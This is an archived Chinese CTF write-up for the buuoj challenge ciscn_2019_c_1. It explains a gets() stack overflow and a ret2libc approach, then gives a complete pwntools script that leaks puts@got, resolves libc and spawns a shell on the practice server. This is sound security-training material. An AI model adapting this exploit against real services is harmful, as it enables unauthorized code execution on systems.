---
title: buuoj - 2019国赛第一题
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/20/ciscn2019c1
published_at: '2023-09-20'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:b9a736a306128d1313aeced5b6487d7db74688454c7776870bc7f4db74c02cb3
---

> **原文标题**：buuoj - 2019国赛第一题
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/20/ciscn2019c1>
> **发布日期**：2023-09-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

From buuoj.

## 文件分析

下载`ciscn_2019_c_1`, NX on, PIE off, RELRO partial
ghidra分析为64位程序

## 解题思路

函数`encrypt()`中存在`gets`，考虑**栈溢出**攻击
.text段中不存在后门函数，并且有nx，考虑ret2libc

**记录首次学会**

1. 获取`pop rdi; ret;`和puts@plt地址
2. 栈溢出打印puts@got
3. 根据puts@got获知靶机使用的libc
4. 将**puts@got**偏移到system@got & shstr@got
5. 回到`gets`函数，重新执行溢出拿到sh

如果一个字节为**0x0a**，**会被截断**！（换行）

## EXPLOIT

```iseeu
from pwn import *
import LibcSearcher
sh = remote('node4.buuoj.cn', 29693)
elf = ELF('ciscn_2019_c_1')

putsPlt = elf.plt['puts']
putsGot = elf.got['puts']
popRdiAddr = 0x0400c83
vulnAddr = 0x004009a0
retAddr = 0x0040099f # 不能带0x0a!!!

sh.sendline(b'1') # 选择1.Encrypt (Vulnerable Function)
sh.sendline(b'0'*0x58 + p64(popRdiAddr) + p64(putsGot) + p64(putsPlt) + p64(vulnAddr))

sh.recvuntil(b'\nI') # skip
sh.recvuntil(b'\nI') # skip
data = sh.recvuntil(b'\nI')
putsGotAddr = u64(data[-8:-2] + b'\0\0')

libc = LibcSearcher.LibcSearcher('puts', putsGotAddr & 0xfff)
libcbase = putsGotAddr - libc.dump('puts')
systemAddr = libcbase + libc.dump('system')
shstrAddr = libcbase + libc.dump('str_bin_sh')

sh.sendline(b'0'*0x58 + p64(popRdiAddr) + p64(shstrAddr) + p64(retAddr) + p64(systemAddr))

sh.interactive()
```

Done.
